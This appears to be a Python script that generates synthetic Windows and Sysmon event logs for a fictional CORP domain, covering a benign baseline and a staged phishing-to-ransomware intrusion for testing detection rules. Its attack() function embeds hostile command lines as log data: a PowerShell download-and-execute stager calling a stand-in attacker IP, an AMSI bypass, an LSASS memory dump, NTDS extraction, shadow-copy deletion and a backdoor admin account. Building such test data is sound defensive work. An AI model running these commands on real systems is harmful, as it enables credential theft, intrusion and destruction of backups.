#!/usr/bin/env python3
"""Generate the synthetic EVTX samples in ``samples/``.

Everything is fabricated for a fictional ``CORP`` domain (documentation IP ranges,
made-up hosts and users). Field names and values follow what Windows and Sysmon log,
so the files exercise the same code paths as real evidence. One file is written per
host and channel, the way logs are collected from real machines.

* ``samples/attack/``   a phishing-to-ransomware intrusion that the bundled rules detect
* ``samples/baseline/`` an ordinary morning on the same network that should produce no hits,
  including the SCCM and Defender activity the bundled filters exist for

Output is deterministic: re-running the script produces byte-identical files.

    python scripts/make_samples.py
"""

from __future__ import annotations

import base64
import sys
import zlib
from collections import defaultdict
from datetime import datetime, timedelta, timezone
from pathlib import Path

ROOT = Path(__file__).resolve().parents[1]
sys.path.insert(0, str(ROOT / "src"))

from sigma_evtx.evtx import EvtxWriter, WriterEvent  # noqa: E402

SECURITY = ("Security", "Microsoft-Windows-Security-Auditing")
SYSTEM_SCM = ("System", "Service Control Manager")
SYSMON = ("Microsoft-Windows-Sysmon/Operational", "Microsoft-Windows-Sysmon")
POWERSHELL = ("Microsoft-Windows-PowerShell/Operational", "Microsoft-Windows-PowerShell")
EVENTLOG = ("Security", "Microsoft-Windows-Eventlog")

DC, FS, WS1, WS2 = "DC01.corp.example", "FS01.corp.example", "WS01.corp.example", "WS02.corp.example"
IP = {DC: "192.0.2.10", FS: "192.0.2.20", WS1: "192.0.2.101", WS2: "192.0.2.102"}
ATTACKER_IP = "198.51.100.66"
DAY = datetime(2026, 3, 14, tzinfo=timezone.utc)
DOMAIN_SID = "S-1-5-21-3623811015-3361044348-30300820"


def at(hh: int, mm: int, ss: int = 0, ms: int = 0) -> datetime:
    return DAY + timedelta(hours=hh, minutes=mm, seconds=ss, milliseconds=ms)


def sid(rid: int) -> str:
    return f"{DOMAIN_SID}-{rid}"


USERS = {
    "alice": 1104,
    "bob": 1105,
    "carol": 1106,
    "dave": 1107,
    "erin": 1108,
    "frank": 1109,
    "grace": 1110,
    "heidi": 1111,
    "ivan": 1112,
    "judy": 1113,
    "svc_sql": 1201,
    "svc_web": 1202,
    "svc_backup": 1203,
    "svc_report": 1204,
}


class Collector:
    """Collect events per (host, channel) and write one EVTX file for each."""

    def __init__(self) -> None:
        self.events: dict[tuple[str, str], list[WriterEvent]] = defaultdict(list)
        self.pid = 4000

    def add(self, ts: datetime, host: str, log: tuple[str, str], eid: int, data: dict[str, object]) -> None:
        channel, provider = log
        self.events[(host, channel)].append(
            WriterEvent(eid, ts, host, channel, provider, {k: str(v) for k, v in data.items()})
        )

    def next_pid(self) -> int:
        self.pid += 68
        return self.pid

    def write(self, folder: Path) -> list[Path]:
        folder.mkdir(parents=True, exist_ok=True)
        for old in folder.glob("*.evtx"):
            old.unlink()
        written = []
        for (host, channel), events in sorted(self.events.items()):
            writer = EvtxWriter()
            writer.extend(sorted(events, key=lambda e: e.timestamp))
            short = {
                "Microsoft-Windows-Sysmon/Operational": "Sysmon",
                "Microsoft-Windows-PowerShell/Operational": "PowerShell",
            }.get(channel, channel)
            path = folder / f"{host.split('.')[0]}-{short}.evtx"
            writer.save(path)
            written.append(path)
        return written


# --- Event builders -----------------------------------------------------------------------
def guid(n: int) -> str:
    return f"{{5770385F-C22A-43E0-BF4C-{n:012X}}}"


def proc(
    c: Collector,
    ts: datetime,
    host: str,
    user: str,
    image: str,
    cmd: str,
    parent: str,
    parent_cmd: str,
    *,
    integrity: str = "Medium",
    original: str | None = None,
) -> None:
    pid = c.next_pid()
    c.add(
        ts,
        host,
        SYSMON,
        1,
        {
            "RuleName": "-",
            "UtcTime": ts.strftime("%Y-%m-%d %H:%M:%S.%f")[:-3],
            "ProcessGuid": guid(pid),
            "ProcessId": pid,
            "Image": image,
            "FileVersion": "10.0.19041.1",
            "Description": "-",
            "Product": "Microsoft® Windows® Operating System",
            "Company": "Microsoft Corporation",
            "OriginalFileName": original or image.rsplit("\\", 1)[-1],
            "CommandLine": cmd,
            "CurrentDirectory": "C:\\Users\\" + user.split("\\")[-1] + "\\",
            "User": user,
            "LogonGuid": guid(1),
            "LogonId": "0x3e7a21",
            "TerminalSessionId": 1,
            "IntegrityLevel": integrity,
            "Hashes": "SHA256=" + format(zlib.crc32(image.encode()), "08X") * 8,
            "ParentProcessGuid": guid(pid - 1),
            "ParentProcessId": pid - 1,
            "ParentImage": parent,
            "ParentCommandLine": parent_cmd,
            "ParentUser": user,
        },
    )


def proc_4688(c: Collector, ts: datetime, host: str, user: str, image: str, cmd: str, parent: str) -> None:
    pid = c.next_pid()
    c.add(
        ts,
        host,
        SECURITY,
        4688,
        {
            "SubjectUserSid": sid(USERS.get(user, 500)),
            "SubjectUserName": user,
            "SubjectDomainName": "CORP",
            "SubjectLogonId": "0x5c1a2f",
            "NewProcessId": hex(pid),
            "NewProcessName": image,
            "TokenElevationType": "%%1937",
            "ProcessId": hex(pid - 4),
            "CommandLine": cmd,
            "TargetUserSid": "S-1-0-0",
            "TargetUserName": "-",
            "TargetDomainName": "-",
            "TargetLogonId": "0x0",
            "ParentProcessName": parent,
            "MandatoryLabel": "S-1-16-12288",
        },
    )


def logon(
    c: Collector,
    ts: datetime,
    host: str,
    user: str,
    logon_type: int,
    ip: str,
    *,
    workstation: str = "-",
    package: str = "Kerberos",
) -> None:
    c.add(
        ts,
        host,
        SECURITY,
        4624,
        {
            "SubjectUserSid": "S-1-0-0",
            "SubjectUserName": "-",
            "SubjectDomainName": "-",
            "SubjectLogonId": "0x0",
            "TargetUserSid": sid(USERS[user]),
            "TargetUserName": user,
            "TargetDomainName": "CORP",
            "TargetLogonId": hex(0x400000 + int(ts.timestamp()) % 0xFFFF),
            "LogonType": logon_type,
            "LogonProcessName": "Kerberos" if package == "Kerberos" else "NtLmSsp ",
            "AuthenticationPackageName": package,
            "WorkstationName": workstation,
            "LogonGuid": "{00000000-0000-0000-0000-000000000000}",
            "TransmittedServices": "-",
            "LmPackageName": "NTLM V2" if package == "NTLM" else "-",
            "KeyLength": 0,
            "ProcessId": "0x0",
            "ProcessName": "-",
            "IpAddress": ip,
            "IpPort": "49712" if ip != "-" else "0",
            "ImpersonationLevel": "%%1833",
            "ElevatedToken": "%%1843",
        },
    )


def failed_logon(c: Collector, ts: datetime, host: str, user: str, ip: str, workstation: str) -> None:
    c.add(
        ts,
        host,
        SECURITY,
        4625,
        {
            "SubjectUserSid": "S-1-0-0",
            "SubjectUserName": "-",
            "SubjectDomainName": "-",
            "SubjectLogonId": "0x0",
            "TargetUserSid": "S-1-0-0",
            "TargetUserName": user,
            "TargetDomainName": "CORP",
            "Status": "0xc000006d",
            "FailureReason": "%%2313",
            "SubStatus": "0xc000006a",
            "LogonType": 3,
            "LogonProcessName": "NtLmSsp ",
            "AuthenticationPackageName": "NTLM",
            "WorkstationName": workstation,
            "TransmittedServices": "-",
            "LmPackageName": "-",
            "KeyLength": 0,
            "ProcessId": "0x0",
            "ProcessName": "-",
            "IpAddress": ip,
            "IpPort": "51234",
        },
    )


def tgs(c: Collector, ts: datetime, user: str, service: str, ip: str, enc: str) -> None:
    c.add(
        ts,
        DC,
        SECURITY,
        4769,
        {
            "TargetUserName": f"{user}@CORP.EXAMPLE",
            "TargetDomainName": "CORP.EXAMPLE",
            "ServiceName": service,
            "ServiceSid": sid(USERS.get(service, 1500)),
            "TicketOptions": "0x40810000",
            "TicketEncryptionType": enc,
            "IpAddress": f"::ffff:{ip}",
            "IpPort": "50123",
            "Status": "0x0",
            "LogonGuid": guid(77),
            "TransmittedServices": "-",
        },
    )


def script_block(c: Collector, ts: datetime, host: str, text: str, path: str = "") -> None:
    c.add(
        ts,
        host,
        POWERSHELL,
        4104,
        {
            "MessageNumber": 1,
            "MessageTotal": 1,
            "ScriptBlockText": text,
            "ScriptBlockId": guid(len(text)),
            "Path": path,
        },
    )


def net_conn(
    c: Collector, ts: datetime, host: str, user: str, image: str, dst: str, port: int, hostname: str = ""
) -> None:
    c.add(
        ts,
        host,
        SYSMON,
        3,
        {
            "RuleName": "-",
            "UtcTime": ts.strftime("%Y-%m-%d %H:%M:%S.%f")[:-3],
            "ProcessGuid": guid(9),
            "ProcessId": 5120,
            "Image": image,
            "User": user,
            "Protocol": "tcp",
            "Initiated": "true",
            "SourceIsIpv6": "false",
            "SourceIp": IP[host],
            "SourceHostname": host,
            "SourcePort": 52001,
            "SourcePortName": "-",
            "DestinationIsIpv6": "false",
            "DestinationIp": dst,
            "DestinationHostname": hostname,
            "DestinationPort": port,
            "DestinationPortName": "https" if port == 443 else "http",
        },
    )


def dns(c: Collector, ts: datetime, host: str, image: str, query: str, answer: str) -> None:
    c.add(
        ts,
        host,
        SYSMON,
        22,
        {
            "RuleName": "-",
            "UtcTime": ts.strftime("%Y-%m-%d %H:%M:%S.%f")[:-3],
            "ProcessGuid": guid(9),
            "ProcessId": 5120,
            "QueryName": query,
            "QueryStatus": "0",
            "QueryResults": f"::ffff:{answer};",
            "Image": image,
            "User": "CORP\\alice",
        },
    )


def lsass_access(c: Collector, ts: datetime, host: str, source: str, access: str, user: str) -> None:
    c.add(
        ts,
        host,
        SYSMON,
        10,
        {
            "RuleName": "-",
            "UtcTime": ts.strftime("%Y-%m-%d %H:%M:%S.%f")[:-3],
            "SourceProcessGUID": guid(31),
            "SourceProcessId": 6012,
            "SourceThreadId": 6016,
            "SourceImage": source,
            "TargetProcessGUID": guid(2),
            "TargetProcessId": 712,
            "TargetImage": "C:\\Windows\\system32\\lsass.exe",
            "GrantedAccess": access,
            "CallTrace": "C:\\Windows\\SYSTEM32\\ntdll.dll+9d4c4|C:\\Windows\\System32\\KERNELBASE.dll+2c13e|UNKNOWN",
            "SourceUser": user,
            "TargetUser": "NT AUTHORITY\\SYSTEM",
        },
    )


def reg_set(c: Collector, ts: datetime, host: str, image: str, key: str, details: str, user: str) -> None:
    c.add(
        ts,
        host,
        SYSMON,
        13,
        {
            "RuleName": "T1060,RunKey",
            "EventType": "SetValue",
            "UtcTime": ts.strftime("%Y-%m-%d %H:%M:%S.%f")[:-3],
            "ProcessGuid": guid(40),
            "ProcessId": 6100,
            "Image": image,
            "TargetObject": key,
            "Details": details,
            "User": user,
        },
    )


def service_install(c: Collector, ts: datetime, host: str, name: str, path: str, account: str = "LocalSystem"):
    c.add(
        ts,
        host,
        SYSTEM_SCM,
        7045,
        {
            "ServiceName": name,
            "ImagePath": path,
            "ServiceType": "user mode service",
            "StartType": "demand start",
            "AccountName": account,
        },
    )


def ps_enc(script: str) -> str:
    return base64.b64encode(script.encode("utf-16-le")).decode("ascii")


# --- Scenarios ----------------------------------------------------------------------------
def baseline() -> Collector:
    c = Collector()
    explorer = "C:\\Windows\\explorer.exe"
    for minute, (user, host) in enumerate([("alice", WS1), ("bob", WS2), ("carol", WS1), ("dave", WS2)]):
        logon(c, at(7, 55 + minute), DC, user, 3, IP[host], workstation=host.split(".")[0])
        logon(c, at(7, 55 + minute, 2), host, user, 2, "127.0.0.1")
    failed_logon(c, at(8, 1), DC, "bob", IP[WS2], "WS02")
    failed_logon(c, at(8, 1, 9), DC, "bob", IP[WS2], "WS02")
    for i, svc in enumerate(["svc_sql", "svc_web", "svc_report"]):
        tgs(c, at(8, 3, i * 7), "alice", svc, IP[WS1], "0x12")  # AES256: normal
    tgs(c, at(8, 4), "carol", "svc_backup", IP[WS1], "0x17")  # one legacy RC4 ticket: below threshold
    proc(
        c,
        at(8, 5),
        WS1,
        "CORP\\alice",
        "C:\\Program Files\\Google\\Chrome\\Application\\chrome.exe",
        '"C:\\Program Files\\Google\\Chrome\\Application\\chrome.exe"',
        explorer,
        "C:\\Windows\\Explorer.EXE",
    )
    proc(
        c,
        at(8, 6),
        WS1,
        "CORP\\alice",
        "C:\\Program Files\\Microsoft Office\\root\\Office16\\WINWORD.EXE",
        '"C:\\Program Files\\Microsoft Office\\root\\Office16\\WINWORD.EXE" /n "Q1 plan.docx"',
        explorer,
        "C:\\Windows\\Explorer.EXE",
    )
    proc(
        c,
        at(8, 7),
        WS2,
        "CORP\\bob",
        "C:\\Windows\\System32\\cmd.exe",
        "cmd.exe /c ipconfig /all",
        explorer,
        "C:\\Windows\\Explorer.EXE",
    )
    sccm = ps_enc("Get-CimInstance Win32_OperatingSystem | Select-Object Caption, Version")
    proc(
        c,
        at(8, 10),
        WS1,
        "NT AUTHORITY\\SYSTEM",
        "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe",
        f"powershell.exe -NoLogo -NonInteractive -ExecutionPolicy Bypass -EncodedCommand {sccm}",
        "C:\\Windows\\CCM\\CcmExec.exe",
        "C:\\Windows\\CCM\\CcmExec.exe",
        integrity="System",
        original="PowerShell.EXE",
    )
    script_block(c, at(8, 10, 1), WS1, "Get-CimInstance Win32_OperatingSystem | Select-Object Caption, Version")
    script_block(
        c,
        at(8, 12),
        WS2,
        "Get-ChildItem -Path $env:USERPROFILE\\Documents -Filter *.xlsx | Sort LastWriteTime",
        "C:\\Users\\bob\\Documents\\tidy.ps1",
    )
    net_conn(
        c,
        at(8, 5, 3),
        WS1,
        "CORP\\alice",
        "C:\\Program Files\\Google\\Chrome\\Application\\chrome.exe",
        "203.0.113.80",
        443,
        "intranet.example",
    )
    net_conn(
        c,
        at(8, 10, 2),
        WS1,
        "NT AUTHORITY\\SYSTEM",
        "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe",
        IP[FS],
        445,
        "FS01.corp.example",
    )
    dns(
        c, at(8, 5, 2), WS1, "C:\\Program Files\\Google\\Chrome\\Application\\chrome.exe", "pastebin.com", "203.0.113.5"
    )
    dns(
        c,
        at(8, 5, 2, 400),
        WS1,
        "C:\\Program Files\\Google\\Chrome\\Application\\chrome.exe",
        "intranet.example",
        "203.0.113.80",
    )
    lsass_access(
        c,
        at(8, 20),
        WS1,
        "C:\\ProgramData\\Microsoft\\Windows Defender\\Platform\\4.18.24090.11-0\\MsMpEng.exe",
        "0x1fffff",
        "NT AUTHORITY\\SYSTEM",
    )
    lsass_access(c, at(8, 21), WS1, "C:\\Windows\\system32\\svchost.exe", "0x1410", "NT AUTHORITY\\SYSTEM")
    reg_set(
        c,
        at(8, 30),
        WS2,
        "C:\\Program Files\\Microsoft\\Teams\\Update.exe",
        "HKU\\" + sid(1105) + "\\Software\\Microsoft\\Windows\\CurrentVersion\\Run\\com.squirrel.Teams",
        '"C:\\Program Files\\Microsoft\\Teams\\Update.exe" --processStart "Teams.exe"',
        "CORP\\bob",
    )
    service_install(
        c,
        at(8, 40),
        FS,
        "Google Updater Service",
        '"C:\\Program Files (x86)\\Google\\GoogleUpdater\\updater.exe" --system --windows-service',
    )
    return c


def attack() -> Collector:
    c = Collector()
    explorer = "C:\\Windows\\explorer.exe"
    word = "C:\\Program Files\\Microsoft Office\\root\\Office16\\WINWORD.EXE"
    cmd = "C:\\Windows\\System32\\cmd.exe"
    ps = "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe"
    alice = "CORP\\alice"

    # 1. Password spray from the internet-facing VPN range, then a hit on alice.
    sprayed = ["bob", "carol", "dave", "erin", "frank", "grace", "heidi", "ivan", "judy"]
    for i, user in enumerate(sprayed):
        failed_logon(c, at(8, 58, i * 6), DC, user, ATTACKER_IP, "KALI")
    logon(c, at(9, 2, 10), DC, "alice", 3, ATTACKER_IP, workstation="KALI", package="NTLM")

    # 2. Phishing document drops an encoded PowerShell stager.
    stager = "IEX (New-Object Net.WebClient).DownloadString('http://198.51.100.66/a.ps1')"
    proc(
        c,
        at(9, 5),
        WS1,
        alice,
        word,
        f'"{word}" /n "C:\\Users\\alice\\Downloads\\Invoice_4471.docm"',
        explorer,
        "C:\\Windows\\Explorer.EXE",
    )
    proc(
        c,
        at(9, 5, 2),
        WS1,
        alice,
        cmd,
        f"cmd.exe /c powershell -nop -w hidden /enc {ps_enc(stager)}",
        word,
        f'"{word}" /n "C:\\Users\\alice\\Downloads\\Invoice_4471.docm"',
    )
    proc(
        c,
        at(9, 5, 2, 300),
        WS1,
        alice,
        ps,
        f"powershell  -nop -w hidden /enc {ps_enc(stager)}",
        cmd,
        f"cmd.exe /c powershell -nop -w hidden /enc {ps_enc(stager)}",
        original="PowerShell.EXE",
    )
    script_block(c, at(9, 5, 3), WS1, stager)
    dns(c, at(9, 5, 3, 200), WS1, ps, "paste.ee", "203.0.113.44")
    net_conn(c, at(9, 5, 3, 500), WS1, alice, ps, ATTACKER_IP, 80)
    script_block(
        c,
        at(9, 5, 4),
        WS1,
        "[Ref].Assembly.GetType('System.Management.Automation.AmsiUtils').GetField('amsiInitFailed',"
        "'NonPublic,Static').SetValue($null,$true)",
    )

    # 3. Persistence via a Run key.
    reg_set(
        c,
        at(9, 7),
        WS1,
        ps,
        "HKU\\" + sid(1104) + "\\Software\\Microsoft\\Windows\\CurrentVersion\\Run\\OneDriveUpdate",
        "C:\\Users\\alice\\AppData\\Roaming\\Microsoft\\odu.exe",
        alice,
    )

    # 4. Discovery burst.
    proc(c, at(9, 10), WS1, alice, "C:\\Windows\\System32\\whoami.exe", "whoami /all", ps, "powershell")
    proc(
        c,
        at(9, 10, 40),
        WS1,
        alice,
        "C:\\Windows\\System32\\net.exe",
        'net group "Domain Admins" /domain',
        ps,
        "powershell",
    )
    proc(
        c,
        at(9, 11, 30),
        WS1,
        alice,
        "C:\\Windows\\System32\\nltest.exe",
        "nltest /dclist:corp.example",
        ps,
        "powershell",
    )

    # 5. Kerberoasting from WS01.
    for i, svc in enumerate(["svc_sql", "svc_web", "svc_backup", "svc_report"]):
        tgs(c, at(9, 12, i), "alice", svc, IP[WS1], "0x17")

    # 6. Credential dumping.
    rundll = "C:\\Windows\\System32\\rundll32.exe"
    proc(
        c,
        at(9, 15),
        WS1,
        alice,
        rundll,
        "rundll32.exe C:\\Windows\\System32\\comsvcs.dll, MiniDump 712 C:\\Users\\Public\\lsass.dmp full",
        ps,
        "powershell",
        integrity="High",
    )
    lsass_access(c, at(9, 15, 1), WS1, rundll, "0x1fffff", alice)

    # 7. Lateral movement to the DC with an smbexec-style service, then NTDS theft (DC has no Sysmon: 4688).
    logon(c, at(9, 19, 58), DC, "svc_backup", 3, IP[WS1], workstation="WS01", package="NTLM")
    service_install(
        c,
        at(9, 20),
        DC,
        "BTOBTO",
        "%COMSPEC% /Q /c echo cd ^> \\\\127.0.0.1\\C$\\__output 2^>^&1 > %TEMP%\\execute.bat & "
        "%COMSPEC% /Q /c %TEMP%\\execute.bat & del %TEMP%\\execute.bat",
    )
    proc_4688(
        c,
        at(9, 22),
        DC,
        "svc_backup",
        "C:\\Windows\\System32\\ntdsutil.exe",
        'ntdsutil.exe "ac i ntds" "ifm" "create full C:\\Windows\\Temp\\x" q q',
        cmd,
    )

    # 8. Backdoor domain admin.
    new_sid = sid(1301)
    c.add(
        at(9, 25),
        DC,
        SECURITY,
        4720,
        {
            "TargetUserName": "helpdesk2",
            "TargetDomainName": "CORP",
            "TargetSid": new_sid,
            "SubjectUserSid": sid(1203),
            "SubjectUserName": "svc_backup",
            "SubjectDomainName": "CORP",
            "SubjectLogonId": "0x7a1c3",
            "SamAccountName": "helpdesk2",
            "DisplayName": "%%1793",
            "UserPrincipalName": "-",
            "UserAccountControl": "%%2080 %%2082 %%2084",
        },
    )
    c.add(
        at(9, 26, 30),
        DC,
        SECURITY,
        4728,
        {
            "MemberName": "CN=helpdesk2,CN=Users,DC=corp,DC=example",
            "MemberSid": new_sid,
            "TargetUserName": "Domain Admins",
            "TargetDomainName": "CORP",
            "TargetSid": sid(512),
            "SubjectUserSid": sid(1203),
            "SubjectUserName": "svc_backup",
            "SubjectDomainName": "CORP",
            "SubjectLogonId": "0x7a1c3",
            "PrivilegeList": "-",
        },
    )

    # 9. Impact on the file server, then anti-forensics on the DC.
    proc(
        c,
        at(9, 30),
        FS,
        "CORP\\helpdesk2",
        "C:\\Windows\\System32\\vssadmin.exe",
        "vssadmin.exe delete shadows /all /quiet",
        cmd,
        "cmd.exe /c C:\\Windows\\Temp\\r.bat",
        integrity="High",
    )
    c.add(
        at(9, 31),
        DC,
        EVENTLOG,
        1102,
        {
            "SubjectUserSid": sid(1301),
            "SubjectUserName": "helpdesk2",
            "SubjectDomainName": "CORP",
            "SubjectLogonId": "0x9c2e1",
        },
    )
    return c


def main() -> None:
    for name, scenario in (("baseline", baseline()), ("attack", attack())):
        for path in scenario.write(ROOT / "samples" / name):
            print(path.relative_to(ROOT))


if __name__ == "__main__":
    main()
